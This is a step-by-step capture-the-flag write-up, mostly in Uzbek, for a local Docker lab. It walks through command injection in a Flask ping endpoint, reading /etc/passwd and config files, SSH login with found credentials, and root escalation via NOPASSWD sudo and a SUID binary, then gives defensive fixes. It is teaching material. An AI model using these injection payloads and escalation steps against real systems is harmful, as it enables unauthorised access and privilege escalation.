# 🎓 Docker Lab - Step-by-Step Writeup

## Step-by-Step Solution

### Step 1: Web Sayt Topiladi (Discover Web Application)

```bash
# Container ishga tushirish
docker-compose up -d

# Web saytga kiriladi
curl http://localhost:5000/
```

**Output:**
```
Welcome to Docker Lab
Bu lab siz quyidagi security concepts-ni o'rganishingiz uchun mo'ljallangan:
- Command Injection
- System Enumeration
- SSH Access
- Privilege Escalation
```

---

### Step 2: Command Injection Aniqlanadi (Identify Command Injection)

**Web saytga kiriladi:**
```
http://localhost:5000/ping
```

**Zaif kod:**
```python
cmd = f"ping -c 1 {target}"  # Input sanitize qilinmagan!
result = subprocess.check_output(cmd, shell=True, ...)
```

**Exploit:**
```
Input: 127.0.0.1; whoami
Command: ping -c 1 127.0.0.1; whoami
Result: 
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.100 ms
www-data
```

---

### Step 3: Tizim Enumeratsiya Qilinadi (System Enumeration)

```bash
# Command injection orqali tizim info olish
Payload: 127.0.0.1; cat /etc/passwd | grep hacker

# Output:
hacker:x:1000:1000::/home/hacker:/bin/bash
```

**Kerakli ma'lumotlar:**
- OS: Linux
- Foydalanuvchi: hacker
- Potensial SSH access

```bash
# SSH port tekshirish
Payload: 127.0.0.1; ss -tuln | grep 22
```

---

### Step 4: user.txt Topiladi (Find User Flag)

```bash
# Method 1: Web endpoint
http://localhost:5000/flag

# Method 2: Command injection
Payload: 127.0.0.1; cat /var/www/html/user.txt

# Flag: FLAG{web_vulnerability_found}
```

---

### Step 5: SSH Credential Topiladi (Discover SSH Credentials)

```bash
# Command injection orqali SSH config ko'rish
Payload: 127.0.0.1; cat /etc/ssh/sshd_config | grep -i root

# Output: PermitRootLogin yes
```

```bash
# Web app direktoryasida credentials topish
Payload: 127.0.0.1; find /var/www/html -type f -exec grep -l "password\|credential" {} \;

# Credentials:
# Username: hacker
# Password: hackerpass456 (from Dockerfile yoki environment)
```

---

### Step 6: SSH orqali Kiriladi (SSH Access)

```bash
# SSH'ga kiriladi
ssh -p 2222 hacker@localhost

# Password: hackerpass456

# Connection successful!
hacker@dockerlab-challenge:~$
```

---

### Step 7: sudo -l Tekshiriladi (Check Sudo Permissions)

```bash
sudo -l

# Output:
# User hacker may run the following commands on dockerlab-challenge:
#     (ALL) NOPASSWD: /usr/local/bin/getflag
#     (ALL) NOPASSWD: /usr/bin/cat
```

**Tahlil:**
- SUID binary: `/usr/local/bin/getflag`
- Password bemasiz sudo: `/usr/bin/cat`
- Privilege escalation imkoni bor!

---

### Step 8: Privilege Escalation Qilinadi (Elevate Privileges)

**Method 1: SUID binary (Recommended)**
```bash
/usr/local/bin/getflag

# Output: FLAG{root_privilege_escalation}
```

**Method 2: Sudo cat**
```bash
sudo cat /root/root.txt

# Output: FLAG{root_privilege_escalation}
```

**Method 3: Sudo bash**
```bash
sudo /bin/bash

# Root shell olinadi!
# root@dockerlab-challenge:/#
```

---

### Step 9: root.txt Olinadi (Capture Root Flag)

```bash
# Method 1: SUID binary
/usr/local/bin/getflag
# Output: FLAG{root_privilege_escalation}

# Method 2: Root shell
sudo /bin/bash
cat /root/root.txt
# Output: FLAG{root_privilege_escalation}
```

---

## 📊 Summary Table

| Step | Goal | Method | Result |
|------|------|--------|--------|
| 1 | Web App | HTTP/Browser | Found Flask app at :5000 |
| 2 | Vulnerability | Code analysis | Command injection in /ping |
| 3 | Enumeration | Command injection | System & user info |
| 4 | User Flag | Web exploit | `FLAG{web_vulnerability_found}` |
| 5 | Credentials | Enumeration | SSH: hacker:hackerpass456 |
| 6 | SSH Access | SSH login | Shell access |
| 7 | Sudo Perms | `sudo -l` | SUID privileges found |
| 8 | Root Access | Escalation | Root shell achieved |
| 9 | Root Flag | File read | `FLAG{root_privilege_escalation}` |

---

## 🔐 Security Lessons

### 1. Command Injection Prevention
```python
# ❌ ZAIF
cmd = f"ping -c 1 {target}"
result = subprocess.check_output(cmd, shell=True)

# ✅ XAVFSIZ
result = subprocess.check_output(['ping', '-c', '1', target])
```

### 2. Input Validation
```python
import re
if not re.match(r'^[a-zA-Z0-9.-]+$', target):
    return "Invalid input"
```

### 3. Information Disclosure
- Tizim info expose qilmaslik
- Error messages'da tafsilot ko'rsatmaslik
- Internal paths hide qilish

### 4. Weak Credentials
- Kuchli password'lar ishlatish
- Brute force attack'larga qarshi himoya
- Credential rotation

### 5. Sudo Misconfiguration
```bash
# ❌ ZAIF: NOPASSWD
hacker ALL=(ALL) NOPASSWD: /usr/bin/cat

# ✅ XAVFSIZ: Password requirement
hacker ALL=(ALL) /usr/bin/cat
```

### 6. SUID Binary Security
```bash
# ❌ ZAIF: Root owner + SUID
-rwsr-xr-x root:root /usr/local/bin/getflag

# ✅ XAVFSIZ: Minimal permissions
-rwxr-xr-x hacker:hacker /usr/local/bin/getflag
```

---

## 🌐 Qo'shimcha Resources

- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [Linux Privilege Escalation Guide](https://gtfobins.github.io/)
- [SSH Security Best Practices](https://man.openbsd.org/ssh_config)
- [Docker Security](https://docs.docker.com/engine/security/)

---

## 📞 Savol/Muammolar

Agarda muammo bo'lsa, quyidagilarni tekshiring:

1. **Port conflicts**: 
   ```bash
   lsof -i :5000
   lsof -i :2222
   ```

2. **Container logs**:
   ```bash
   docker-compose logs -f
   ```

3. **Container restart**:
   ```bash
   docker-compose restart
   docker-compose down && docker-compose up -d
   ```

4. **Clean rebuild**:
   ```bash
   docker-compose down -v
   docker system prune -a
   docker-compose up -d --build
   ```
